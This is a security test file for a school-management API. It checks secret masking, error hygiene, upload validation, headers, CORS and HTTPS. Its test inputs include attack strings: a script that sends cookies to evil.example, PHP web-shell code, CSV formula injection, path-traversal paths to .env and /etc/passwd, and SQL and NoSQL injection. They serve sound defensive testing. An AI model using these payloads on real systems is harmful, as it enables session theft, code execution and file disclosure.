/**
 * Sensitive data, input/output handling and transport headers
 * (OWASP ASVS V5, V8, V12, V14 — API3 excessive data exposure, API8 misconfiguration).
 */
import fs from "fs";
import path from "path";
import { app, request, getApp, prisma, loginAs, createUser, bearer, tokenFor, Session } from "../helpers";
import { listRoutes } from "./routes";
import { resolve } from "./resolve";
import { seedSchool, SeededSchool, FUser } from "./fixtures";
import { protectCnic } from "../../src/modules/auth/identity.utils";
import { encrypt, isEncrypted } from "../../src/utils/crypto";
import { isHttpUrl } from "../../src/utils/safeUrl";
import { neutraliseFormula } from "../../src/utils/export";
import { env } from "../../src/config/env";
import { uploadRoot } from "../../src/utils/upload";

const API = "/api/v1";

/** Keys that must never appear in any API response, at any depth. */
const FORBIDDEN_KEYS = /^(passwordHash|password|twoFactorSecret|twoFactorTempSecret|twoFactorBackupCodes|codeHash|tokenHash|cnicHash|otp|otpCode|refreshTokenHash|resetToken|loginAttempts|pdfKey)$/i;
/** Values that betray a secret whatever the key is called. */
const FORBIDDEN_VALUES: Array<[string, RegExp]> = [
  ["bcrypt hash", /\$2[aby]\$\d{2}\$[./A-Za-z0-9]{20,}/],
  ["encrypted blob", /enc:v1:/],
  ["TOTP provisioning URI", /otpauth:\/\//],
];

function scan(value: unknown, where: string, out: string[], trail = ""): void {
  if (Array.isArray(value)) return value.forEach((v, i) => scan(v, where, out, `${trail}[${i > 0 ? "n" : 0}]`));
  if (value && typeof value === "object") {
    for (const [k, v] of Object.entries(value as Record<string, unknown>)) {
      if (FORBIDDEN_KEYS.test(k) && v !== null && v !== undefined) out.push(`${where}: key "${trail}.${k}"`);
      scan(v, where, out, `${trail}.${k}`);
    }
    return;
  }
  if (typeof value === "string") for (const [label, re] of FORBIDDEN_VALUES) if (re.test(value)) out.push(`${where}: ${label} at ${trail}`);
}

describe("sensitive fields never leave the API", () => {
  let S: SeededSchool;
  let owner: Session;
  const CNICS: Record<string, string> = {};

  beforeAll(async () => {
    S = await seedSchool();
    owner = await loginAs("SUPER_ADMIN");
    let n = 0;
    for (const u of [S.s1, S.s2, S.parent1, S.parent2, S.classTeacher, S.mathTeacher, S.admin, S.principal]) {
      const cnic = `35202-${String(1000001 + n++).padStart(7, "0")}-${n % 10}`;
      CNICS[u.id] = cnic;
      await prisma.user.update({ where: { id: u.id }, data: { ...protectCnic(cnic), twoFactorSecret: encrypt("JBSWY3DPEHPK3PXP"), twoFactorBackupCodes: ["a".repeat(64)], passwordHash: "$2a$12$abcdefghijklmnopqrstuuJ4nq1l2nq1l2nq1l2nq1l2nq1l2nq1l2" } });
    }
  }, 120000);

  it("CNIC / B-Form and 2FA secrets are encrypted at rest (AES-256-GCM), with a keyed lookup hash", async () => {
    const rows = await prisma.user.findMany({ where: { id: { in: Object.keys(CNICS) } } });
    for (const r of rows) {
      expect(isEncrypted(r.cnic as string)).toBe(true);
      expect(r.cnic).not.toContain(CNICS[r.id].slice(6, 13));
      expect(r.cnicHash).toMatch(/^[a-f0-9]{64}$/);
      expect(r.cnicHash).not.toContain(CNICS[r.id].replace(/-/g, ""));
      expect(isEncrypted(r.twoFactorSecret as string)).toBe(true);
    }
    // created through the API → same protection
    const cnic = "35202-9988776-5";
    const res = await request(app).post(`${API}/school-admin/teachers`).set(bearer(S.admin.token)).send({ firstName: "Naveed", lastName: "Akhtar", phone: "03011234567", cnic, sendWelcomeSms: false });
    expect(res.status).toBe(201);
    const stored = await prisma.user.findUniqueOrThrow({ where: { id: res.body.data.id } });
    expect(isEncrypted(stored.cnic as string)).toBe(true);
    expect(JSON.stringify(stored)).not.toContain("9988776");
    // no CNIC or secret is held in clear text anywhere in the User table
    const clear = await prisma.$queryRaw<Array<{ n: bigint }>>`SELECT COUNT(*) AS n FROM "User" WHERE ("cnic" IS NOT NULL AND "cnic" NOT LIKE 'enc:v1:%') OR ("twoFactorSecret" IS NOT NULL AND "twoFactorSecret" NOT LIKE 'enc:v1:%')`;
    expect(Number(clear[0].n)).toBe(0);
  });

  it("no GET response of any role contains a password hash, 2FA secret, OTP/refresh hash or encrypted blob", async () => {
    const routes = listRoutes(getApp()).filter((r) => r.method === "GET" && r.path.startsWith(API) && !/\/(health|metrics)/.test(r.path));
    const actors: Array<[string, FUser | { token: string }, string]> = [
      ["PRINCIPAL", S.principal, ""], ["ADMIN", S.admin, ""], ["TEACHER", S.classTeacher, ""], ["STUDENT", S.s1, ""], ["PARENT", S.parent1, ""],
      ["SUPER_ADMIN", { token: owner.token }, `tenantId=${S.tenantId}`],
    ];
    const problems: string[] = [];
    let jsonBodies = 0;
    for (const r of routes) {
      const superAdminArea = /\/(super-admin|advertisement\/admin)/.test(r.path);
      let url = r.path;
      if (r.path.includes(":")) {
        const params = superAdminArea ? { id: /schools/.test(r.path) ? S.tenantId : /users/.test(r.path) ? S.principal.id : S.ids.student } : resolve(r.path, S.ids);
        if (!params) continue;
        url = r.path.replace(/:([A-Za-z]+)/g, (_m, n) => (params as Record<string, string>)[n] ?? (params as Record<string, string>).id);
      }
      for (const [role, actor, extra] of actors) {
        for (const qs of [extra, [extra, "limit=100&format=json&status=all"].filter(Boolean).join("&")]) {
          const res = await request(app).get(qs ? `${url}?${qs}` : url).set(bearer(actor.token));
          if (res.status >= 500) problems.push(`${r.path} as ${role} → ${res.status}`);
          if (res.status !== 200 || !/json/.test(String(res.headers["content-type"]))) continue;
          jsonBodies++;
          scan(res.body, `GET ${r.path.replace(API, "")} as ${role}`, problems);
        }
      }
    }
    expect([...new Set(problems)]).toEqual([]);
    expect(jsonBodies).toBeGreaterThan(400);
  }, 600000);

  it("sign-in, profile and account-creation responses are free of secrets too", async () => {
    const u = await createUser("TEACHER");
    const problems: string[] = [];
    const login = await request(app).post(`${API}/auth/login`).send({ uniqueId: u.uniqueId, password: "Test@12345" });
    expect(login.status).toBe(200);
    const { accessToken, refreshToken } = login.body.data.tokens;
    scan({ ...login.body, data: { ...login.body.data, tokens: undefined } }, "POST /auth/login", problems);
    for (const [method, url, body] of [
      ["get", "/auth/me", undefined], ["put", "/auth/me", { firstName: "Zed" }], ["patch", "/users/me", { city: "Lahore" }], ["get", "/auth/sessions", undefined],
      ["get", "/auth/2fa/status", undefined], ["post", "/auth/refresh", { refreshToken }], ["get", "/notifications/devices", undefined],
    ] as const) {
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const res = await (request(app) as any)[method](`${API}${url}`).set(bearer(accessToken)).send(body);
      expect([url, res.status]).toEqual([url, 200]);
      scan(method === "post" ? { ...res.body, data: { ...res.body.data, tokens: undefined } } : res.body, `${method.toUpperCase()} ${url}`, problems);
    }
    const student = await request(app).post(`${API}/school-admin/students`).set(bearer(S.admin.token)).send({ firstName: "Hamza", classId: S.ids.class, sectionId: S.ids.section, bForm: "35202-5556667-8", parent: { firstName: "Waqar", phone: "03021234567", cnic: "35202-1112223-4" }, sendWelcomeSms: false });
    expect(student.status).toBe(201);
    scan(student.body, "POST /school-admin/students", problems);
    expect(problems).toEqual([]);
  });

  it("identity numbers are masked in every list; only a single-record view for administration shows the full number", async () => {
    const mine = CNICS[S.s1.id];
    const digits = (v: string) => v.replace(/-/g, "");
    const all = Object.values(CNICS).flatMap((c) => [c, digits(c), c.slice(6, 13)]);
    const lists = listRoutes(getApp()).filter((r) => r.method === "GET" && r.path.startsWith(API) && !r.path.includes(":") && !/\/(health|metrics)/.test(r.path));
    const actors: Array<[string, { token: string }, string]> = [
      ["PRINCIPAL", S.principal, ""], ["ADMIN", S.admin, ""], ["TEACHER", S.classTeacher, ""], ["STUDENT", S.s2, ""], ["PARENT", S.parent2, ""],
      ["SUPER_ADMIN", { token: owner.token }, `tenantId=${S.tenantId}&`],
    ];
    const problems: string[] = [];
    for (const r of lists) {
      for (const [role, actor, extra] of actors) {
        const res = await request(app).get(`${r.path}?${extra}limit=100&status=all&format=json&q=3520&search=3520`).set(bearer(actor.token));
        const text = res.text ?? "";
        // a user's own profile endpoints show their own masked number; nobody's full number may be in a list
        const hit = all.find((needle) => text.includes(needle));
        if (hit) problems.push(`${r.path.replace(API, "")} as ${role} contains a full identity number`);
      }
    }
    expect(problems).toEqual([]);

    const list = await request(app).get(`${API}/school-admin/students?limit=100`).set(bearer(S.admin.token));
    const row = list.body.data.find((x: { id: string }) => x.id === S.s1.id);
    expect(row.cnic).toBeNull();
    expect(row.bForm).toBeNull();
    expect(row.cnicMasked).toBe(`${mine.slice(0, 5)}-*******-${mine.slice(-1)}`);
    const detail = await request(app).get(`${API}/school-admin/students/${S.s1.id}`).set(bearer(S.admin.token));
    expect(detail.body.data.bForm).toBe(mine);
    // teachers, classmates and other parents never see it, on any route
    for (const actor of [S.classTeacher, S.mathTeacher, S.s2, S.parent2]) {
      for (const url of [`/teacher/students/${S.s1.id}`, `/teacher/classes/${S.ids.class}/students`, `/communication/contacts`, `/parent/children`, `/student/teachers`, `/report/students/${S.s1.id}/summary`]) {
        const res = await request(app).get(`${API}${url}`).set(bearer(actor.token));
        expect([url, (res.text ?? "").includes(mine) || (res.text ?? "").includes(mine.slice(6, 13))]).toEqual([url, false]);
      }
    }
    // own profile: masked only
    const me = await request(app).get(`${API}/users/me`).set(bearer(S.s1.token));
    expect(me.text).not.toContain(mine.slice(6, 12));
  }, 300000);

  it("errors never expose stack traces, SQL, file paths or the framework", async () => {
    const probes = [
      await request(app).get(`${API}/does-not-exist`),
      await request(app).get(`${API}/fee/records/not-a-uuid`).set(bearer(S.admin.token)),
      await request(app).get(`${API}/school-admin/students?page=-1&limit=999999&sortBy=passwordHash`).set(bearer(S.admin.token)),
      await request(app).get(`${API}/school-admin/students?search=${encodeURIComponent("'; DROP TABLE \"User\"; --")}`).set(bearer(S.admin.token)),
      await request(app).get(`${API}/school-admin/students?search[$ne]=1&classId[]=x`).set(bearer(S.admin.token)),
      await request(app).post(`${API}/auth/login`).set("Content-Type", "application/json").send('{"uniqueId":{"$gt":""},"password":{"$gt":""}}'),
      await request(app).post(`${API}/auth/login`).send({ uniqueId: "x' OR '1'='1", password: "x' OR '1'='1" }),
    ];
    for (const res of probes) {
      expect(res.status).toBeLessThan(500);
      // a search for SQL text is just a search that finds nothing; everything else is refused
      if (res.status === 200) expect(res.body.data).toEqual([]);
      else expect(res.status).toBeGreaterThanOrEqual(400);
      expect(res.text).not.toMatch(/prisma|postgres|SELECT |at \w+ \(|node_modules|\/home\/|\.ts:\d+|stack/i);
      expect(res.headers["x-powered-by"]).toBeUndefined();
    }
    expect(await prisma.user.count()).toBeGreaterThan(0); // the table is still there
  });
});

describe("stored content cannot attack another user's screen", () => {
  it("markup is stripped from stored text and script/data URLs are refused in every link field", async () => {
    const principal = await loginAs("PRINCIPAL");
    const notice = await request(app)
      .post(`${API}/communication/announcements`)
      .set(principal.auth)
      .send({ title: 'Sports day <img src=x onerror="alert(1)">', content: "<script>fetch('//evil.example/'+document.cookie)</script>Bring <b>water</b>", notify: false });
    expect(notice.status).toBe(201);
    const stored = await prisma.announcement.findUniqueOrThrow({ where: { id: notice.body.data.id } });
    expect(stored.title).toBe("Sports day");
    expect(stored.content).toBe("Bring water");

    const credentialed = "https://user:pass@evil.example/"; // refused by isHttpUrl fields; harmless in a plain link
    const evil = ["javascript:alert(document.cookie)", "JaVaScRiPt:alert(1)", "java\tscript:alert(1)", "java\nscript:alert(1)", " javascript:alert(1)", "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "vbscript:msgbox(1)", "file:///etc/passwd", "https://ok.example/\"><script>alert(1)</script>", "//evil.example/x", "ftp://evil.example/x"];
    expect(isHttpUrl(credentialed)).toBe(false);
    for (const url of evil) expect([url, isHttpUrl(url)]).toEqual([url, false]);
    for (const ok of ["https://cdn.acadivo.pk/a/b.png", "http://localhost:5000/uploads/acadivo/x/images/1_ab.png", "https://example.com/path?x=1&y=2#frag"]) expect([ok, isHttpUrl(ok)]).toEqual([ok, true]);

    const student = await loginAs("STUDENT", { tenant: principal.tenant });
    const owner = await loginAs("SUPER_ADMIN");
    for (const url of evil) {
      const attempts: Array<[string, () => PromiseLike<{ status: number }>]> = [
        ["avatar (users/me)", () => request(app).patch(`${API}/users/me`).set(student.auth).send({ avatar: url })],
        ["avatar (auth/me)", () => request(app).put(`${API}/auth/me`).set(student.auth).send({ avatar: url })],
        ["avatar (student/profile)", () => request(app).put(`${API}/student/profile`).set(student.auth).send({ avatar: url })],
        ["notice attachment (school-admin)", () => request(app).post(`${API}/school-admin/announcements`).set(principal.auth).send({ title: "T", content: "C", notify: false, attachments: [{ url, name: "file" }] })],
        ["notice attachment (communication)", () => request(app).post(`${API}/communication/announcements`).set(principal.auth).send({ title: "Title", content: "C", notify: false, attachments: [{ url, name: "file" }] })],
        ["ad link", () => request(app).post(`${API}/super-admin/advertisements`).set(owner.auth).send({ title: "Offer", description: "d", linkUrl: url, targetAudience: "ALL" })],
        ["ad image", () => request(app).post(`${API}/super-admin/advertisements`).set(owner.auth).send({ title: "Offer", description: "d", imageUrl: url, targetAudience: "ALL" })],
      ];
      for (const [field, attempt] of attempts) {
        const res = await attempt();
        expect([field, url.slice(0, 24), res.status]).toEqual([field, url.slice(0, 24), 400]);
      }
    }
    const me = await prisma.user.findUniqueOrThrow({ where: { id: student.user.id } });
    expect(me.avatar ?? "").not.toMatch(/script|data:/i);
    expect(await prisma.advertisement.count({ where: { OR: [{ linkUrl: { contains: "script" } }, { imageUrl: { contains: "script" } }] } })).toBe(0);
  });

  it("spreadsheet exports neutralise formula cells (CSV injection)", async () => {
    for (const cell of ["=HYPERLINK(\"http://evil\",\"x\")", "+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)", "\t=1+1", "\r=1+1"]) expect(neutraliseFormula(cell).startsWith("'")).toBe(true);
    for (const safe of ["+923001234567", "-5", "Ali Khan", "5-A"]) expect(neutraliseFormula(safe)).toBe(safe);

    const admin = await loginAs("ADMIN");
    const s = await createUser("STUDENT", { tenant: admin.tenant, firstName: "=cmd|' /C calc'!A0", lastName: "@SUM(A1)", city: "+HYPERLINK(\"http://evil\")" });
    const csv = await request(app).get(`${API}/export/students?format=csv`).set(admin.auth);
    expect(csv.status).toBe(200);
    expect(csv.headers["content-type"]).toMatch(/text\/csv/);
    expect(csv.headers["content-disposition"]).toMatch(/^attachment; filename="students_\d{4}-\d{2}-\d{2}\.csv"$/);
    const line = csv.text.split("\r\n").find((l) => l.includes(s.uniqueId))!;
    expect(line).toBeDefined();
    const cells = line.split(/,(?=(?:[^"]*"[^"]*")*[^"]*$)/).map((c) => c.replace(/^"|"$/g, ""));
    for (const c of cells) expect(/^[=+@\t\r]/.test(c) && !/^\+\d+$/.test(c)).toBe(false);
    expect(line).toContain("'=cmd|");
    expect(line).toContain("'+HYPERLINK");
  });

  it("PDFs are built from data, not markup: hostile text cannot break the generator", async () => {
    const S = await seedSchool();
    await prisma.result.update({ where: { id: S.ids.result }, data: { teacherRemarks: "<script>app.alert(1)</script> ) /JS (app.alert(1)) >> endobj %PDF-1.7 {{7*7}} \u202e" } });
    await prisma.user.update({ where: { id: S.s1.id }, data: { firstName: "Robert'); DROP TABLE", lastName: "</title><script>" } });
    const card = await request(app).get(`${API}/result/${S.ids.result}/card.pdf`).set(bearer(S.parent1.token)).buffer(true).parse((res, cb) => { const chunks: Buffer[] = []; res.on("data", (c: Buffer) => chunks.push(c)); res.on("end", () => cb(null, Buffer.concat(chunks))); });
    expect(card.status).toBe(200);
    expect(card.headers["content-type"]).toMatch(/application\/pdf/);
    expect(card.headers["content-disposition"]).toMatch(/^(attachment|inline); filename="[A-Za-z0-9._-]+\.pdf"$/);
    const pdf = card.body as Buffer;
    expect(pdf.subarray(0, 5).toString()).toBe("%PDF-");
    expect(pdf.toString("latin1")).not.toMatch(/\/JavaScript|\/JS\s*\(|\/OpenAction|\/Launch|\/AA\s/);
  });
});

describe("file uploads", () => {
  let user: Session;
  const png = Buffer.concat([Buffer.from("89504e470d0a1a0a", "hex"), Buffer.alloc(64, 1)]);
  const post = (kind: string, buf: Buffer, filename: string, contentType: string) => request(app).post(`${API}/upload/${kind}`).set(user.auth).attach("file", buf, { filename, contentType });

  beforeAll(async () => {
    user = await loginAs("TEACHER");
  });

  it("requires authentication and accepts only allow-listed types whose bytes match", async () => {
    expect((await request(app).post(`${API}/upload/image`).attach("file", png, { filename: "a.png", contentType: "image/png" })).status).toBe(401);
    const bad: Array<[string, Buffer, string, string, string]> = [
      ["executable renamed to .png", Buffer.from("MZ\x90\x00\x03\x00\x00\x00binary"), "photo.png", "image/png", "image"],
      ["HTML claiming to be a PNG", Buffer.from("<html><script>alert(1)</script></html>"), "x.png", "image/png", "image"],
      ["SVG (scriptable image)", Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'), "x.svg", "image/svg+xml", "image"],
      ["HTML document", Buffer.from("<html><script>alert(1)</script></html>"), "x.html", "text/html", "file"],
      ["JavaScript", Buffer.from("alert(1)"), "x.js", "application/javascript", "file"],
      ["PHP as PDF", Buffer.from("<?php system($_GET['c']); ?>"), "shell.pdf", "application/pdf", "document"],
      ["zip claiming to be a PDF", Buffer.from("504b0304deadbeef", "hex"), "x.pdf", "application/pdf", "document"],
      ["binary claiming to be text", Buffer.concat([Buffer.from("MZ"), Buffer.alloc(40, 0)]), "x.txt", "text/plain", "file"],
      ["PDF sent to the image endpoint", Buffer.from("%PDF-1.4 x"), "x.pdf", "application/pdf", "image"],
      ["empty file", Buffer.alloc(0), "x.png", "image/png", "image"],
    ];
    for (const [label, buf, name, type, kind] of bad) {
      const res = await post(kind, buf, name, type);
      expect([label, res.status]).toEqual([label, 400]);
    }
    const tooBig = await post("image", Buffer.concat([png, Buffer.alloc(5 * 1024 * 1024 + 10, 1)]), "big.png", "image/png");
    expect([400, 413]).toContain(tooBig.status);
    const sixFiles = request(app).post(`${API}/upload/multiple`).set(user.auth);
    for (let i = 0; i < 6; i++) sixFiles.attach("files", png, { filename: `f${i}.png`, contentType: "image/png" });
    expect([400, 413]).toContain((await sixFiles).status);
  });

  it("stores under a server-chosen name inside the tenant folder — the client's filename is never used as a path", async () => {
    const before = fs.existsSync("/tmp/pwned.png");
    const res = await post("image", png, "../../../../../../tmp/pwned.png", "image/png");
    expect(res.status).toBe(201);
    expect(fs.existsSync("/tmp/pwned.png")).toBe(before);
    const url: string = res.body.data.url;
    expect(url).toMatch(new RegExp(`/uploads/acadivo/${user.tenant.id}/images/\\d+_[a-f0-9]{32}\\.png\\?exp=\\d+&sig=[\\w-]+$`));
    expect(url).not.toContain("pwned");
    const rel = url.slice(url.indexOf("/uploads/") + "/uploads/".length).split("?")[0];
    const onDisk = path.resolve(uploadRoot(), rel);
    expect(onDisk.startsWith(uploadRoot() + path.sep)).toBe(true);
    expect(fs.existsSync(onDisk)).toBe(true);

    for (const name of ["evil.php.png", "x.png\u0000.html", "<script>.png", "..\\..\\windows\\x.png", "a".repeat(400) + ".png"]) {
      const r = await post("image", png, name, "image/png");
      // a NUL byte makes the multipart header itself invalid → clean 400, never a crash
      expect([name.slice(0, 20), r.status]).toEqual([name.slice(0, 20), name.includes("\u0000") ? 400 : 201]);
      if (r.status === 201) expect(r.body.data.url.split("?")[0]).toMatch(/\/images\/\d+_[a-f0-9]{32}\.png$/);
    }
  });

  it("served files cannot be sniffed, documents always download, and the folder cannot be escaped", async () => {
    const img = await post("image", png, "a.png", "image/png");
    const doc = await post("document", Buffer.from("%PDF-1.4\n<script>alert(1)</script>"), "a.pdf", "application/pdf");
    const txt = await post("file", Buffer.from("<html><script>alert(1)</script></html>"), "a.txt", "text/plain");
    const p = (r: { body: { data: { url: string } } }) => r.body.data.url.slice(r.body.data.url.indexOf("/uploads/"));
    const served = await request(app).get(p(img));
    expect(served.status).toBe(200);
    expect(served.headers["x-content-type-options"]).toBe("nosniff");
    expect(served.headers["content-type"]).toBe("image/png");
    for (const r of [doc, txt]) {
      const s = await request(app).get(p(r));
      expect(s.status).toBe(200);
      expect(s.headers["x-content-type-options"]).toBe("nosniff");
      expect(s.headers["content-disposition"]).toMatch(/^attachment/);
      expect(s.headers["content-type"]).not.toMatch(/html|javascript/);
    }
    for (const escape of ["/uploads/../package.json", "/uploads/..%2f..%2fpackage.json", "/uploads/%2e%2e/%2e%2e/.env", "/uploads/....//....//.env", "/uploads/.env", "/uploads/acadivo/../../.env", "/uploads/", "/uploads/acadivo/"]) {
      const res = await request(app).get(escape);
      expect([escape, [400, 403, 404].includes(res.status)]).toEqual([escape, true]);
      expect(res.text).not.toMatch(/DATABASE_URL|JWT_|"dependencies"/);
    }
  });
});

describe("security headers, CORS and transport", () => {
  it("sets a strict header set on every response and hides the framework", async () => {
    for (const res of [await request(app).get(`${API}/health`), await request(app).get(`${API}/users/me`), await request(app).post(`${API}/auth/login`).send({})]) {
      const h = res.headers;
      expect(h["x-powered-by"]).toBeUndefined();
      expect(h["x-content-type-options"]).toBe("nosniff");
      expect(h["x-frame-options"]).toBe("DENY");
      expect(h["referrer-policy"]).toBe("no-referrer");
      expect(h["content-security-policy"]).toContain("default-src 'none'");
      expect(h["content-security-policy"]).toContain("frame-ancestors 'none'");
      expect(h["content-security-policy"]).toMatch(/script-src 'self'(;|$)/);
      expect(h["content-security-policy"]).toContain("object-src 'none'");
      expect(h["content-security-policy"]).not.toMatch(/unsafe-eval|script-src[^;]*unsafe-inline|default-src[^;]*\*/);
      expect(h["cross-origin-opener-policy"]).toBe("same-origin");
      expect(h["x-dns-prefetch-control"]).toBe("off");
      expect(h["x-download-options"]).toBe("noopen");
    }
  });

  it("CORS: only configured origins are reflected; never a wildcard together with credentials", async () => {
    const good = process.env.WEB_URL || "http://localhost:3000";
    for (const origin of ["https://evil.example", "https://acadivo.pk.evil.example", "null", `${good}.evil.example`, "http://localhost:3000@evil.example"]) {
      for (const res of [
        await request(app).options(`${API}/auth/login`).set("Origin", origin).set("Access-Control-Request-Method", "POST").set("Access-Control-Request-Headers", "authorization,content-type"),
        await request(app).get(`${API}/health`).set("Origin", origin),
      ]) {
        expect([origin, res.headers["access-control-allow-origin"]]).toEqual([origin, undefined]);
      }
    }
    const ok = await request(app).options(`${API}/auth/login`).set("Origin", good).set("Access-Control-Request-Method", "POST");
    expect(ok.headers["access-control-allow-origin"]).toBe(good);
    expect(ok.headers["access-control-allow-origin"]).not.toBe("*");
    expect(ok.headers["access-control-allow-credentials"]).toBe("true");
    expect(ok.headers["vary"]).toMatch(/Origin/i);
    expect(ok.headers["access-control-allow-methods"]).not.toMatch(/TRACE|CONNECT/);
  });

  it("production: plain HTTP is refused or redirected, HTTPS responses carry HSTS, metrics need a token", async () => {
    const e = env as { NODE_ENV: string };
    const prevEnv = e.NODE_ENV;
    const prevToken = process.env.METRICS_TOKEN;
    e.NODE_ENV = "production";
    process.env.METRICS_TOKEN = "metrics-token-for-this-test-0123456789";
    try {
      const get = await request(app).get(`${API}/users/me`).set("Host", "api.acadivo.pk");
      expect(get.status).toBe(301);
      expect(get.headers.location).toBe(`https://api.acadivo.pk${API}/users/me`);
      const forgedHost = await request(app).get(`${API}/users/me`).set("Host", "evil.example/@x\\y");
      expect(forgedHost.status).toBe(400);
      const post = await request(app).post(`${API}/auth/login`).send({ uniqueId: "x", password: "y" });
      expect([post.status, post.body.error.code]).toEqual([403, "HTTPS_REQUIRED"]);

      const https = await request(app).get(`${API}/users/me`).set("X-Forwarded-Proto", "https");
      expect(https.status).toBe(401);
      expect(https.headers["strict-transport-security"]).toMatch(/max-age=(\d+)/);
      expect(Number(/max-age=(\d+)/.exec(https.headers["strict-transport-security"])![1])).toBeGreaterThanOrEqual(31536000);
      expect(https.headers["strict-transport-security"]).toContain("includeSubDomains");

      // health stays reachable for the load balancer; metrics do not leak
      expect((await request(app).get(`${API}/health/live`)).status).toBe(200);
      for (const path of ["/metrics", "/metrics/json"]) {
        expect((await request(app).get(`${API}${path}`).set("X-Forwarded-Proto", "https")).status).toBe(404);
        expect((await request(app).get(`${API}${path}`).set("X-Forwarded-Proto", "https").set("Authorization", "Bearer wrong")).status).toBe(404);
        const admin = await createUser("SUPER_ADMIN");
        expect((await request(app).get(`${API}${path}`).set("X-Forwarded-Proto", "https").set(bearer(tokenFor(admin)))).status).toBe(404);
        expect((await request(app).get(`${API}${path}`).set("X-Forwarded-Proto", "https").set("Authorization", `Bearer ${process.env.METRICS_TOKEN}`)).status).toBe(200);
      }
      // errors in production carry no internals
      const err = await request(app).get(`${API}/fee/records/not-a-uuid`).set("X-Forwarded-Proto", "https").set(bearer(tokenFor(await createUser("ADMIN"))));
      expect(err.text).not.toMatch(/stack|prisma|\.ts:/i);
    } finally {
      e.NODE_ENV = prevEnv;
      if (prevToken === undefined) delete process.env.METRICS_TOKEN;
      else process.env.METRICS_TOKEN = prevToken;
    }
  });

  it("request bodies are bounded; the only cookie is the httpOnly refresh cookie, which authenticates nothing but /auth/refresh", async () => {
    const huge = await request(app).post(`${API}/auth/login`).send({ uniqueId: "x", password: "y", pad: "x".repeat(1_100_000) });
    expect(huge.status).toBe(413);
    const u = await createUser("TEACHER");
    const login = await request(app).post(`${API}/auth/login`).send({ uniqueId: u.uniqueId, password: "Test@12345" });
    expect(login.status).toBe(200);
    // exactly one cookie: the web refresh cookie (CSRF rules: tests/security/web-cookie.test.ts)
    const cookies = login.headers["set-cookie"] as unknown as string[];
    expect(cookies).toHaveLength(1);
    expect(cookies[0]).toMatch(/^acadivo_rt=[^;]+; Max-Age=\d+; Path=\/api\/v1\/auth; Expires=[^;]+; HttpOnly; SameSite=Lax$/);
    expect((await request(app).get(`${API}/users/me`).set("Cookie", cookies[0].split(";")[0])).status).toBe(401);
    // a session cookie alone authenticates nothing
    const viaCookie = await request(app).get(`${API}/users/me`).set("Cookie", `token=${login.body.data.tokens.accessToken}; accessToken=${login.body.data.tokens.accessToken}`);
    expect(viaCookie.status).toBe(401);
    // nor does a token in the query string (it would end up in logs and Referer headers)
    const viaQuery = await request(app).get(`${API}/users/me?token=${login.body.data.tokens.accessToken}&access_token=${login.body.data.tokens.accessToken}`);
    expect(viaQuery.status).toBe(401);
  });
});
